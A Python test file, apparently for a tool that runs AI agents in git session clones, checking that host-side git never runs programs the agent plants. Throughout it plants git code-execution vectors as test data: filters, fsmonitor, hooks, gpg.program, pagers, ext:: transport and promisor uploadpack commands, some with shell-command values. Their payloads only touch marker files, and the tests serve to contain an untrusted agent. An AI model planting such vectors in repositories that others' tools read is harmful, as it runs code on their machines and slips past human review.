#!/usr/bin/env python3
# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0

"""Host-side git on the agent's clone never runs a program the clone names.

The agent writes its clone (`~/.nsight-sessions/<name>`): .git/config, hooks, info/attributes,
.gitattributes, the .git entry itself. Every host script that runs git on it goes through
libexec/nsight-clone-git (nsight_clonegit.git_cmd/git_env). Each test plants one way git could run a
program (a script that touches a marker), drives the real host command, and checks that the
marker is absent and the command still gives the honest answer.
"""
import json
import os
import pty
import select
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
NSIGHT = REPO / "bin" / "nsight"
LIBEXEC = REPO / "libexec"
WRAPPER = LIBEXEC / "nsight-clone-git"
sys.path.insert(0, str(LIBEXEC))
import nsight_clonegit  # noqa: E402
from tests.helpers import (LISTING_PODMAN, bash_functions, configure_provider, fake_programs,  # noqa: E402
                           installed_libexec)
from tests.limits import run_limited  # noqa: E402

NAME = "calm-wide-river"
BRANCH = "nsight/" + NAME

class CloneGitBase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name).resolve()
        self.home, self.sessions = self.base / "home", self.base / "sessions"
        self.marks = self.base / "marks"
        self.bin = self.base / "bin"
        for d in (self.home, self.sessions, self.marks):
            d.mkdir()
        fake_programs(self.bin, podman=LISTING_PODMAN)
        gitconfig = self.base / "gitconfig"
        gitconfig.write_text("[user]\n\tname = t\n\temail = t@example.com\n"
                             "[init]\n\tdefaultBranch = main\n"
                             "[protocol \"file\"]\n\tallow = always\n")
        self.env = {
            "PATH": "%s:%s" % (self.bin, os.environ["PATH"]), "HOME": str(self.base),
            "NSIGHT_HOME": str(self.home), "NSIGHT_SESSIONS": str(self.sessions),
            "NSIGHT_LIBEXEC": str(LIBEXEC), "PODMAN_LOG": str(self.base / "podman.log"),
            "RUNNING": "", "GIT_CONFIG_NOSYSTEM": "1", "GIT_CONFIG_GLOBAL": str(gitconfig)}
        # An evil program: `evil NAME` leaves marks/NAME, passes stdin through (a filter).
        self.evil = self.base / "evil"
        self.evil.write_text('#!/bin/sh\ntouch "%s/${1:-ran}"\ncat\n' % self.marks)
        self.evil.chmod(0o755)
        self.src = self.base / "src"
        self.git("init", "-q", str(self.src))
        (self.src / "a.txt").write_text("a\n")
        self.git("-C", self.src, "add", "a.txt")
        self.git("-C", self.src, "commit", "-qm", "base")
        self.clone = self.sessions / NAME
        self.git("clone", "-q", str(self.src), str(self.clone))
        self.git("-C", self.clone, "checkout", "-qb", BRANCH)
        (self.clone / "b.txt").write_text("b\n")
        self.git("-C", self.clone, "add", "b.txt")
        self.git("-C", self.clone, "commit", "-qm", "work")
        (self.clone / ".git" / "info" / "exclude").write_text(".nsight/\n")
        (self.clone / ".nsight").mkdir()
        host = self.home / "sessions" / NAME / "host.json"
        host.parent.mkdir(parents=True)
        host.write_text(json.dumps({"name": NAME, "source": str(self.src), "branch": BRANCH,
                                    "base": "main", "created": "2026-01-01T00:00:00Z"}))

    # ── helpers ──
    def git(self, *args, cwd=None):
        return subprocess.run(["git", *map(str, args)], check=True, env=self.env, cwd=cwd,
                              capture_output=True, text=True).stdout

    def cfg(self, key, value, repo=None):
        self.git("-C", repo or self.clone, "config", key, value)

    def evil_cmd(self, mark):
        return "%s %s" % (self.evil, mark)

    def hook(self, name, mark=None, hooks_dir=None):
        d = hooks_dir or (self.clone / ".git" / "hooks")
        d.mkdir(parents=True, exist_ok=True)
        (d / name).write_text('#!/bin/sh\ntouch "%s/%s"\n' % (self.marks, mark or "hook-" + name))
        (d / name).chmod(0o755)

    def dirty_same_size(self):
        """A modification git can only see by hashing the file (same size): the clean filter
        runs for it."""
        (self.clone / "a.txt").write_text("z\n")
        self.stat_dirty(self.clone / "a.txt")

    @staticmethod
    def stat_dirty(path):
        """An mtime past the index's (whole seconds), unlike any its entry records: git has to
        look at the file again."""
        t = time.time() + 2
        os.utime(path, (t, t))

    def marked(self):
        return sorted(p.name for p in self.marks.iterdir())

    def run_cmd(self, argv, stdin="", env=None, timeout=120):
        """Under tests.limits: a hang, a memory or disk runaway ends the command, its whole
        process group, fast; r.stopped says so."""
        return run_limited(argv, input=stdin, env=dict(self.env, **(env or {})), timeout=timeout)

    def nsight(self, *args, stdin="", env=None):
        return self.run_cmd(["bash", str(NSIGHT), *args], stdin, env)

    def rm_declined(self):
        """`nsight session rm` up to its dirty check, declined: the clone stays."""
        r = self.nsight("session", "rm", NAME, stdin="n\n")
        self.assertTrue(self.clone.exists(), r.stdout + r.stderr)
        return r

    def assert_rm_sees_dirty(self):
        r = self.rm_declined()
        self.assertIn("uncommitted changes", r.stdout, r.stderr)
        self.assertIn("Aborted", r.stderr)
        self.assertEqual(self.marked(), [], r.stderr)

    def wrapper(self, *args, env=None, timeout=120):
        return self.run_cmd([str(WRAPPER), str(self.clone), *args], env=env, timeout=timeout)


class DirtyCheck(CloneGitBase):
    """`nsight session rm`'s uncommitted-changes check (libexec/nsight-session-rm)."""

    def test_honest_clean_clone_is_removed_without_prompt(self):
        r = self.nsight("session", "rm", NAME)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("uncommitted", r.stdout)
        self.assertFalse(self.clone.exists())

    def test_a_session_without_a_repository_is_removed_without_prompt(self):
        shutil.rmtree(self.clone / ".git")
        r = self.nsight("session", "rm", NAME)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertFalse(self.clone.exists())

    def test_honest_untracked_file_is_dirty(self):
        (self.clone / "new.c").write_text("x")
        self.assert_rm_sees_dirty()

    def test_filter_clean_via_info_attributes(self):
        (self.clone / ".git" / "info" / "attributes").write_text("* filter=ev\n")
        self.cfg("filter.ev.clean", self.evil_cmd("clean"))
        self.cfg("filter.ev.smudge", self.evil_cmd("smudge"))
        self.dirty_same_size()
        self.assert_rm_sees_dirty()

    def test_filter_process_required_via_gitattributes(self):
        (self.clone / ".gitattributes").write_text("*.txt filter=Odd.Name\n")
        self.git("-C", self.clone, "add", ".gitattributes")
        self.git("-C", self.clone, "commit", "-qm", "attrs")
        self.cfg("filter.Odd.Name.process", self.evil_cmd("process"))
        self.cfg("filter.Odd.Name.clean", self.evil_cmd("clean"))
        self.cfg("filter.Odd.Name.required", "true")
        self.dirty_same_size()
        self.assert_rm_sees_dirty()

    def test_fsmonitor(self):
        self.cfg("core.fsmonitor", self.evil_cmd("fsmonitor"))
        (self.clone / "new.c").write_text("x")
        self.assert_rm_sees_dirty()

    def test_include_path_pulls_in_a_filter(self):
        inc = self.clone / ".git" / "more.cfg"
        inc.write_text('[filter "inc"]\n\tclean = %s\n' % self.evil_cmd("include"))
        self.cfg("include.path", str(inc))
        (self.clone / ".git" / "info" / "attributes").write_text("* filter=inc\n")
        self.dirty_same_size()
        self.assert_rm_sees_dirty()

    def test_includeif_onbranch_pulls_in_a_filter(self):
        inc = self.clone / ".git" / "more.cfg"
        inc.write_text('[filter "inc"]\n\tclean = %s\n' % self.evil_cmd("includeif"))
        self.cfg("includeIf.onbranch:nsight/**.path", str(inc))
        (self.clone / ".git" / "info" / "attributes").write_text("* filter=inc\n")
        self.dirty_same_size()
        self.assert_rm_sees_dirty()

    def test_hooks_dir_and_hookspath_post_index_change(self):
        self.hook("post-index-change")
        other = self.clone / ".git" / "myhooks"
        self.hook("post-index-change", "hookspath", hooks_dir=other)
        self.cfg("core.hooksPath", str(other))
        self.stat_dirty(self.clone / "a.txt")  # status refreshes (and would write) the index
        (self.clone / "new.c").write_text("x")
        self.assert_rm_sees_dirty()

    def test_hook_post_index_change_without_hookspath(self):
        self.hook("post-index-change")
        self.stat_dirty(self.clone / "a.txt")
        (self.clone / "new.c").write_text("x")
        self.assert_rm_sees_dirty()

    def test_config_based_hook(self):
        self.cfg("hook.ev.command", self.evil_cmd("confighook"))
        self.cfg("hook.ev.event", "post-index-change")
        self.stat_dirty(self.clone / "a.txt")
        (self.clone / "new.c").write_text("x")
        self.assert_rm_sees_dirty()

    def test_submodule_with_its_own_filter(self):
        inner = self.base / "inner"
        self.git("init", "-q", str(inner))
        (inner / "f").write_text("a\n")
        self.git("-C", inner, "add", "f")
        self.git("-C", inner, "commit", "-qm", "i")
        self.git("-C", self.clone, "submodule", "-q", "add", str(inner), "sm")
        self.git("-C", self.clone, "commit", "-qm", "sm")
        (self.clone / ".git" / "modules" / "sm" / "info").mkdir(exist_ok=True)
        (self.clone / ".git" / "modules" / "sm" / "info" / "attributes").write_text("* filter=sx\n")
        self.cfg("filter.sx.clean", self.evil_cmd("subclean"), repo=self.clone / "sm")
        self.cfg("core.fsmonitor", self.evil_cmd("subfsmonitor"), repo=self.clone / "sm")
        (self.clone / "sm" / "f").write_text("b\n")
        self.stat_dirty(self.clone / "sm" / "f")
        (self.clone / "new.c").write_text("x")
        self.assert_rm_sees_dirty()

    def test_core_worktree_elsewhere(self):
        elsewhere = self.base / "elsewhere"
        elsewhere.mkdir()
        (elsewhere / "a.txt").write_text("q\n")
        (elsewhere / ".gitattributes").write_text("* filter=wt\n")
        self.cfg("filter.wt.clean", self.evil_cmd("worktree"))
        self.cfg("core.worktree", str(elsewhere))
        (self.clone / "new.c").write_text("x")
        self.assert_rm_sees_dirty()

    def test_dot_git_file_pointing_elsewhere(self):
        real = self.clone / ".git"
        moved = self.clone / "hidden-git"
        real.rename(moved)
        (self.clone / ".git").write_text("gitdir: %s\n" % moved)
        (moved / "info" / "attributes").write_text("* filter=gf\n")
        self.cfg("filter.gf.clean", self.evil_cmd("gitfile"), repo=self.clone)
        self.dirty_same_size()
        r = self.rm_declined()
        self.assertEqual(self.marked(), [], r.stderr)
        self.assertIn("Aborted", r.stderr)  # cannot be checked: treated as dirty

    def test_symlinked_dot_git(self):
        real = self.clone / ".git"
        moved = self.base / "moved-git"
        real.rename(moved)
        (self.clone / ".git").symlink_to(moved)
        (moved / "info" / "attributes").write_text("* filter=sl\n")
        self.cfg("filter.sl.clean", self.evil_cmd("symlink"))
        self.dirty_same_size()
        r = self.rm_declined()
        self.assertEqual(self.marked(), [], r.stderr)
        self.assertIn("Aborted", r.stderr)

    def test_inherited_git_environment_is_dropped(self):
        (self.clone / "new.c").write_text("x")
        r = self.nsight("session", "rm", NAME, stdin="n\n", env={
            "GIT_CONFIG_PARAMETERS": "'core.fsmonitor'='%s'" % self.evil_cmd("envparams"),
            "GIT_EXTERNAL_DIFF": self.evil_cmd("extdiff"), "GIT_PAGER": self.evil_cmd("pager")})
        self.assertIn("uncommitted changes", r.stdout, r.stderr)
        self.assertEqual(self.marked(), [], r.stderr)

    def test_running_session_with_force_is_not_inspected_and_asks(self):
        # While the agent runs it can rewrite .git/config between any two reads, so git is not
        # run on the clone at all: removal asks.
        self.cfg("core.fsmonitor", self.evil_cmd("running"))
        r = self.nsight("session", "rm", "--force", NAME, stdin="n\n", env={"RUNNING": NAME})
        self.assertIn("is running", r.stdout + r.stderr)
        self.assertIn("Aborted", r.stderr)
        self.assertTrue(self.clone.exists())
        self.assertEqual(self.marked(), [])
        r = self.nsight("session", "rm", "--force", NAME, stdin="y\n", env={"RUNNING": NAME})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertFalse(self.clone.exists())

    def test_older_than_preview_dirty_tag_and_last_active(self):
        (self.clone / ".git" / "info" / "attributes").write_text("* filter=ev\n")
        self.cfg("filter.ev.clean", self.evil_cmd("older-clean"))
        self.sign_head()
        self.dirty_same_size()
        r = self.nsight("session", "rm", "--older-than", "1h", stdin="n\n")
        self.assertIn("no removable sessions", r.stdout, r.stderr)
        self.assertEqual(self.marked(), [], r.stderr)
        # Old enough: the preview tags it dirty, honestly.
        old = int(time.time()) - 30 * 86400
        self.recommit_at(old)
        self.dirty_same_size()
        r = self.nsight("session", "rm", "--older-than", "1h", stdin="n\n")
        self.assertIn(NAME, r.stdout, r.stderr)
        self.assertIn("[uncommitted changes]", r.stdout, r.stderr)
        self.assertEqual(self.marked(), [], r.stderr)

    def sign_head(self):
        """HEAD becomes a 'signed' commit and log.showSignature + gpg.program run the agent's
        program on any `git log`."""
        raw = self.git("-C", self.clone, "cat-file", "commit", "HEAD")
        head, body = raw.split("\n\n", 1)
        signed = head + "\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n abc\n -----END PGP SIGNATURE-----\n\n" + body
        oid = subprocess.run(["git", "-C", str(self.clone), "hash-object", "-t", "commit", "-w",
                              "--stdin"], input=signed, capture_output=True, text=True,
                             check=True, env=self.env).stdout.strip()
        self.git("-C", self.clone, "update-ref", "HEAD", oid)
        gpg = self.base / "gpg"
        gpg.write_text('#!/bin/sh\ntouch "%s/gpg"\n' % self.marks)
        gpg.chmod(0o755)
        self.cfg("log.showSignature", "true")
        self.cfg("gpg.program", str(gpg))
        self.cfg("gpg.ssh.program", str(gpg))
        self.cfg("gpg.x509.program", str(gpg))
        return oid

    def recommit_at(self, when):
        stamp = "%d +0000" % when
        env = dict(self.env, GIT_AUTHOR_DATE=stamp, GIT_COMMITTER_DATE=stamp)
        subprocess.run(["git", "-C", str(self.clone), "-c", "core.hooksPath=/dev/null",
                        "commit", "-q", "--allow-empty", "-m", "old"],
                       check=True, env=env, capture_output=True)
        self.sign_head()
        os.utime(self.clone, (when, when))
        for m in self.marks.iterdir():  # the test's own commit ran the planted filter
            m.unlink()


class SessionList(CloneGitBase):
    def test_log_signature_gpg_program_does_not_run(self):
        DirtyCheck.sign_head(self)
        r = self.run_cmd([str(LIBEXEC / "nsight-session-list")])
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(NAME, r.stdout)
        self.assertIn("→", r.stdout)  # the last commit's time was read
        self.assertEqual(self.marked(), [], r.stderr)

    def test_fsmonitor_pager_and_hooks_do_not_run(self):
        self.cfg("core.fsmonitor", self.evil_cmd("fsmonitor"))
        self.cfg("core.pager", self.evil_cmd("pager"))
        self.cfg("pager.log", self.evil_cmd("pagerlog"))
        self.hook("post-index-change")
        r = self.run_cmd([str(LIBEXEC / "nsight-session-list")])
        self.assertIn(NAME, r.stdout)
        self.assertEqual(self.marked(), [], r.stderr)


class SessionListGoal(CloneGitBase):
    """`nsight session ls` shows .nsight/goal.md, a file in the agent's clone."""

    def test_a_goal(self):
        (self.clone / ".nsight" / "goal.md").write_text("GOAL: faster gemm\n")
        r = self.run_cmd([str(LIBEXEC / "nsight-session-list")], timeout=30)
        self.assertIn("faster gemm", r.stdout, r.stderr)

    def test_a_symlinked_goal_is_not_read(self):
        secret = self.base / "secret"
        secret.write_text("GOAL: operator-secret\n")
        (self.clone / ".nsight" / "goal.md").symlink_to(secret)
        r = self.run_cmd([str(LIBEXEC / "nsight-session-list")], timeout=30)
        self.assertIn(NAME, r.stdout, r.stderr)
        self.assertNotIn("operator-secret", r.stdout)

    def test_a_fifo_goal_does_not_hang(self):
        os.mkfifo(self.clone / ".nsight" / "goal.md")
        r = self.run_cmd([str(LIBEXEC / "nsight-session-list")], timeout=30)
        self.assertIn(NAME, r.stdout, r.stderr)


class Accept(CloneGitBase):
    """`nsight session accept`: the operator's source repo fetches from the clone; upload-pack
    runs in the clone."""

    def accept(self):
        r = self.nsight("session", "accept", NAME)
        self.assertEqual(r.returncode, 0, r.stderr)
        head = self.git("-C", self.clone, "rev-parse", "refs/heads/" + BRANCH).strip()
        self.assertEqual(self.git("-C", self.src, "rev-parse", "refs/heads/" + BRANCH).strip(),
                         head)
        return r

    def test_honest_accept_fetches_the_branch(self):
        self.accept()
        self.assertEqual(self.marked(), [])
        # and again, after more work (a fast-forward of the branch)
        (self.clone / "c.txt").write_text("c\n")
        self.git("-C", self.clone, "add", "c.txt")
        self.git("-C", self.clone, "commit", "-qm", "more")
        self.accept()

    def commit_in_src_on_branch(self, name, text):
        """The operator's own commit on the accepted branch, as in: check it out, try it, fix it."""
        self.git("-C", self.src, "checkout", "-q", BRANCH)
        (self.src / name).write_text(text)
        self.git("-C", self.src, "add", name)
        self.git("-C", self.src, "commit", "-qm", text.strip())
        sha = self.git("-C", self.src, "rev-parse", "HEAD").strip()
        self.git("-C", self.src, "checkout", "-q", "-")
        return sha

    def clone_commit(self, name, text):
        (self.clone / name).write_text(text)
        self.git("-C", self.clone, "add", name)
        self.git("-C", self.clone, "commit", "-qm", text.strip())

    def src_branch(self):
        return self.git("-C", self.src, "rev-parse", "refs/heads/" + BRANCH).strip()

    def test_accept_refuses_to_replace_commits_the_operator_made_on_the_branch(self):
        self.accept()
        mine = self.commit_in_src_on_branch("mine.txt", "my own fix\n")
        self.clone_commit("c.txt", "more session work\n")
        r = self.nsight("session", "accept", NAME)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("my own fix", r.stderr)  # the commits that would be lost are named
        self.assertIn("refusing", r.stderr)
        self.assertNotIn("done", r.stdout)
        self.assertEqual(self.src_branch(), mine)  # the branch is untouched
        # the remedy the message gives works: keep the commits under another name, accept again
        self.git("-C", self.src, "branch", "-m", BRANCH, BRANCH + "-mine")
        self.accept()
        self.assertEqual(self.git("-C", self.src, "rev-parse", BRANCH + "-mine").strip(), mine)

    def test_accept_refuses_when_the_session_rewrote_the_accepted_history(self):
        self.accept()
        before = self.src_branch()
        self.git("-C", self.clone, "commit", "-q", "--amend", "-m", "rewritten")
        r = self.nsight("session", "accept", NAME)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("refusing", r.stderr)
        self.assertEqual(self.src_branch(), before)

    def test_accept_names_at_most_ten_lost_commits_and_counts_them(self):
        self.accept()
        self.git("-C", self.src, "checkout", "-q", BRANCH)
        for i in range(12):
            (self.src / "m.txt").write_text("%d\n" % i)
            self.git("-C", self.src, "add", "m.txt")
            self.git("-C", self.src, "commit", "-qm", "mine %d" % i)
        self.git("-C", self.src, "checkout", "-q", "-")
        self.clone_commit("c.txt", "more session work\n")
        r = self.nsight("session", "accept", NAME)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("12 commits", r.stderr)
        self.assertEqual(r.stderr.count("mine "), 10)

    def test_accept_into_a_checked_out_branch_says_so(self):
        self.accept()
        self.git("-C", self.src, "checkout", "-q", BRANCH)
        self.clone_commit("c.txt", "more session work\n")
        r = self.nsight("session", "accept", NAME)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("checked out", r.stderr)
        self.assertNotIn("fatal", r.stderr)

    def test_accept_again_with_nothing_new_succeeds_even_with_the_branch_checked_out(self):
        self.accept()
        self.git("-C", self.src, "checkout", "-q", BRANCH)
        r = self.nsight("session", "accept", NAME)
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_alternate_refs_command_with_alternates(self):
        alt = self.base / "alt.git"
        self.git("init", "-q", "--bare", str(alt))
        self.git("-C", alt, "fetch", "-q", str(self.src), "main:main")
        (self.clone / ".git" / "objects" / "info" / "alternates").write_text(
            str(alt / "objects") + "\n")
        self.cfg("core.alternateRefsCommand", self.evil_cmd("altrefs"))
        self.accept()
        self.assertEqual(self.marked(), [])

    def test_pack_objects_hook_fsmonitor_hooks_and_transport_commands(self):
        for key in ("uploadpack.packObjectsHook", "core.fsmonitor", "core.sshCommand",
                    "core.gitProxy", "core.askPass", "credential.helper", "core.pager",
                    "core.editor", "diff.external", "gpg.program"):
            self.cfg(key, self.evil_cmd(key))
        for h in ("pre-upload-pack", "post-upload-pack", "reference-transaction",
                  "pre-auto-gc", "post-index-change"):
            self.hook(h)
        self.cfg("hook.rt.command", self.evil_cmd("confighook"))
        self.cfg("hook.rt.event", "reference-transaction")
        self.cfg("gc.auto", "1")
        self.cfg("transfer.fsckObjects", "true")
        self.accept()
        self.assertEqual(self.marked(), [])

    def test_upload_pack_runs_through_the_wrapper(self):
        # No vector above runs on this git; this pins that the clone side of the fetch is
        # nsight-clone-git's, so a vector a later git adds is covered too.
        log = self.base / "git.log"
        real = shutil.which("git", path=os.environ["PATH"])
        fake_programs(self.bin, git='#!/bin/sh\nprintf "%%s\\n" "$*" >> "%s"\nexec "%s" "$@"\n' % (log, real))
        self.accept()
        fetches = [line for line in log.read_text().splitlines() if " fetch " in line]
        self.assertEqual(len(fetches), 1, fetches)
        self.assertIn("--upload-pack=", fetches[0])
        upload_pack = fetches[0].split("--upload-pack=", 1)[1]
        self.assertIn("nsight-clone-git", upload_pack)
        self.assertIn(" upload-pack ", upload_pack)
        self.assertIn("--no-tags", fetches[0])
        self.assertIn("--no-recurse-submodules", fetches[0])

    def test_a_repository_inside_dot_git_is_not_served(self):
        # upload-pack DIR tries DIR/.git first: a planted <clone>/.git/.git would be served.
        other = self.base / "other"
        self.git("init", "-q", str(other))
        self.git("-C", other, "commit", "-q", "--allow-empty", "-m", "decoy")
        self.git("-C", other, "branch", BRANCH)
        decoy = self.git("-C", other, "rev-parse", BRANCH).strip()
        (self.clone / ".git" / ".git").write_text("gitdir: %s/.git\n" % other)
        self.accept()
        self.assertNotEqual(self.git("-C", self.src, "rev-parse", BRANCH).strip(), decoy)
        (self.clone / ".git" / ".git").unlink()  # and as a git directory
        shutil.copytree(other / ".git", self.clone / ".git" / ".git")
        self.accept()
        self.assertNotEqual(self.git("-C", self.src, "rev-parse", BRANCH).strip(), decoy)

    def test_a_libexec_path_with_a_space_and_a_quote(self):
        odd = self.base / "lib ex'ec $x"
        odd.symlink_to(LIBEXEC)
        r = self.nsight("session", "accept", NAME, env={"NSIGHT_LIBEXEC": str(odd)})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.git("-C", self.src, "rev-parse", BRANCH).strip(),
                         self.git("-C", self.clone, "rev-parse", BRANCH).strip())

    def plant_trap_repo(self):
        """A repository inside the agent's clone, with a hook that leaves a marker."""
        trap = self.clone / "trap"
        self.git("init", "-q", str(trap))
        self.hook("reference-transaction", "trap-hook", hooks_dir=trap / ".git" / "hooks")
        return trap

    def test_a_recorded_source_inside_the_clone_is_refused_at_use(self):
        trap = self.plant_trap_repo()
        link = self.base / "innocent"
        link.symlink_to(trap)
        host = self.home / "sessions" / NAME / "host.json"
        for source in (str(trap), str(link), str(self.base)):
            with self.subTest(source=source):
                rec = json.loads(host.read_text())
                rec["source"] = source
                host.write_text(json.dumps(rec))
                r = self.nsight("session", "accept", NAME)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("refusing to fetch", r.stderr)
                self.assertEqual(self.marked(), [])

    def test_a_record_without_a_source_says_so(self):
        host = self.home / "sessions" / NAME / "host.json"
        rec = json.loads(host.read_text())
        del rec["source"]
        host.write_text(json.dumps(rec))
        r = self.nsight("session", "accept", NAME)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("no usable source repository recorded", r.stderr)
        self.assertNotIn("Traceback", r.stderr)

    def test_a_recorded_branch_other_than_the_sessions_is_refused(self):
        host = self.home / "sessions" / NAME / "host.json"
        rec = json.loads(host.read_text())
        rec["branch"] = "main"
        host.write_text(json.dumps(rec))
        r = self.nsight("session", "accept", NAME)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("not nsight/%s" % NAME, r.stderr)

    def test_no_session_is_made_from_a_repository_in_an_agents_reach(self):
        trap = self.plant_trap_repo()
        configure_provider(self.home)
        r = self.nsight("session", "create", str(trap), "--environment", "nvcr.io/nvidia/cuda:13",
                     env={"NSIGHT_LIBEXEC": str(installed_libexec(self.base))})
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("cannot make a session from", r.stderr)
        self.assertEqual(self.marked(), [])

    def test_a_tag_named_like_the_branch_is_not_what_is_fetched(self):
        # refs/tags/<branch> comes before refs/heads/<branch> when git resolves a short name.
        self.git("-C", self.clone, "tag", BRANCH, "HEAD~1")
        self.accept()  # asserts the source branch is the clone's branch head
        self.git("-C", self.clone, "tag", "-d", BRANCH)
        self.git("-C", self.clone, "tag", "-a", "-m", "t", BRANCH, "HEAD~1")  # annotated
        self.accept()

    def test_the_agents_tags_do_not_reach_the_source(self):
        # A tag `main` in the source would make the review hint `diff main..nsight/x` resolve
        # to the agent's tag, hiding its work.
        self.git("-C", self.clone, "tag", "main")
        self.git("-C", self.clone, "tag", "-a", "-m", "x", "v-agent")
        self.accept()
        self.assertEqual(self.git("-C", self.src, "tag", "--list").strip(), "")

    def test_a_dot_git_file_is_not_followed(self):
        real = self.clone / ".git"
        moved = self.base / "elsewhere.git"
        real.rename(moved)
        (self.clone / ".git").write_text("gitdir: %s\n" % moved)
        r = self.nsight("session", "accept", NAME)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("not a directory", r.stderr)
        r = subprocess.run(["git", "-C", str(self.src), "rev-parse", "--verify", "-q", BRANCH],
                           env=self.env, capture_output=True)
        self.assertNotEqual(r.returncode, 0)


class LazyFetch(CloneGitBase):
    """A clone that says it is a partial clone: git fetches a missing object from the
    "promisor" remote, running remote.<r>.uploadpack (or a transport) the agent chose. This
    reaches every command, on a running clone too, so only the environment may block it."""

    def plant_promisor(self, url=None, keys=None, **extra):
        self.cfg("core.repositoryformatversion", "1")
        self.cfg("extensions.partialClone", "origin")
        self.cfg("remote.origin.promisor", "true")
        self.cfg("remote.origin.url", url or "/nonexistent")
        self.cfg("remote.origin.uploadpack", "touch %s/uploadpack; false" % self.marks)
        self.cfg("protocol.file.allow", "always")
        for k, v in extra.items():
            self.cfg(k.replace("__", "."), v)
        for k, v in (keys or {}).items():
            self.cfg(k, v)

    def drop_object(self, rev):
        oid = self.git("-C", self.clone, "rev-parse", rev).strip()
        (self.clone / ".git" / "objects" / oid[:2] / oid[2:]).unlink()

    def test_session_list(self):
        self.plant_promisor()
        self.drop_object("HEAD")
        r = self.run_cmd([str(LIBEXEC / "nsight-session-list")])
        self.assertIn(NAME, r.stdout, r.stderr)
        self.assertEqual(self.marked(), [], r.stderr)

    def test_wrapper_log_last_active(self):
        self.plant_promisor()
        self.drop_object("HEAD")
        r = self.wrapper("log", "-1", "--format=%at")
        self.assertEqual(self.marked(), [], r.stderr)

    def test_rm_dirty_check_with_heads_tree_missing(self):
        self.plant_promisor()
        self.drop_object("HEAD^{tree}")
        r = self.rm_declined()
        self.assertIn("Aborted", r.stderr)  # cannot be checked: treated as dirty
        self.assertEqual(self.marked(), [], r.stderr)

    def test_ext_transport(self):
        self.plant_promisor(url="ext::sh -c touch%% %s/ext" % self.marks,
                            protocol__ext__allow="always")
        self.drop_object("HEAD")
        r = self.wrapper("log", "-1", "--format=%at")
        self.assertEqual(self.marked(), [], r.stderr)

    def test_no_connection_to_an_agent_chosen_network_url(self):
        with socket.socket() as listener:
            listener.bind(("127.0.0.1", 0))
            listener.listen(1)
            listener.settimeout(1.0)
            port = listener.getsockname()[1]
            self.plant_promisor(url="http://127.0.0.1:%d/x.git" % port,
                                protocol__http__allow="always", protocol__https__allow="always")
            self.drop_object("HEAD")
            # The kernel completes the handshake without accept(): a git that connects then
            # waits for an HTTP answer that never comes.
            r = self.wrapper("log", "-1", "--format=%at", timeout=20)
            if r.stopped:
                self.fail("git connected to the agent's URL and waited for it (%s)" % r.stopped)
            try:
                conn, _ = listener.accept()
                conn.close()
                self.fail("git connected to the agent's URL: " + r.stderr)
            except socket.timeout:
                pass
        self.assertEqual(self.marked(), [], r.stderr)


class LazyFetchBeforeGit244(CloneGitBase):
    """git 2.32-2.43 has no GIT_NO_LAZY_FETCH: simulated on this git by running the real
    scripts with it removed from nsight_clonegit's environment. Then only GIT_ALLOW_PROTOCOL (a
    token no transport, helper or alias can be named after) and the PATH without relative
    entries stand between a planted partial clone and a program the agent chose."""

    plant_promisor = LazyFetch.plant_promisor
    drop_object = LazyFetch.drop_object

    SIM = ("import runpy, sys; sys.path.insert(0, %r); import nsight_clonegit; "
           "base = nsight_clonegit._git_base_env\n"
           "def env(root):\n"
           "    e = base(root); e.pop('GIT_NO_LAZY_FETCH', None); return e\n"
           "nsight_clonegit._git_base_env = env; script = sys.argv[1]; sys.argv = sys.argv[1:]\n"
           "runpy.run_path(script, run_name='__main__')" % str(LIBEXEC))

    def sim(self, script, *args, env=None):
        return self.run_cmd([sys.executable, "-c", self.SIM, str(script), *args], env=env,
                            timeout=60)

    def run_all(self, env=None):
        """Every host command that reads the clone: the list, the last-active log, the
        dirty check's status."""
        out = [self.sim(LIBEXEC / "nsight-session-list", env=env),
               self.sim(WRAPPER, str(self.clone), "log", "-1", "--format=%at", env=env),
               self.sim(WRAPPER, str(self.clone), "status", "--porcelain", env=env)]
        return "".join(r.stderr for r in out)

    def evil_exe(self, path):
        path.write_text('#!/bin/sh\ntouch "%s/helper-$(basename $0)"\nexit 1\n' % self.marks)
        path.chmod(0o755)

    def test_the_simulation_lazily_fetches(self):
        # Proof the simulation is real: without GIT_ALLOW_PROTOCOL either, the
        # uploadpack runs.
        self.plant_promisor()
        self.drop_object("HEAD")
        sim = self.SIM.replace("e.pop('GIT_NO_LAZY_FETCH', None)",
                               "e.pop('GIT_NO_LAZY_FETCH', None); e.pop('GIT_ALLOW_PROTOCOL')")
        self.run_cmd([sys.executable, "-c", sim, str(WRAPPER), str(self.clone), "log", "-1"])
        self.assertEqual(self.marked(), ["uploadpack"])

    def test_uploadpack(self):
        self.plant_promisor(protocol__allow="always")
        self.drop_object("HEAD")
        err = self.run_all()
        self.assertEqual(self.marked(), [], err)

    def test_empty_transport_name_and_an_alias(self):
        # "::foo" names the transport "", run as `git remote-`: the alias remote-.
        self.plant_promisor(url="::foo", keys={"alias.remote-": "!touch %s/alias-empty" % self.marks})
        self.drop_object("HEAD")
        err = self.run_all()
        self.assertEqual(self.marked(), [], err)

    def test_vcs_helper_and_its_alias(self):
        # (an override that empties vcs would name the transport "": alias remote-)
        self.plant_promisor(keys={"remote.origin.vcs": "evil",
                                  "alias.remote-evil": "!touch %s/alias-vcs" % self.marks,
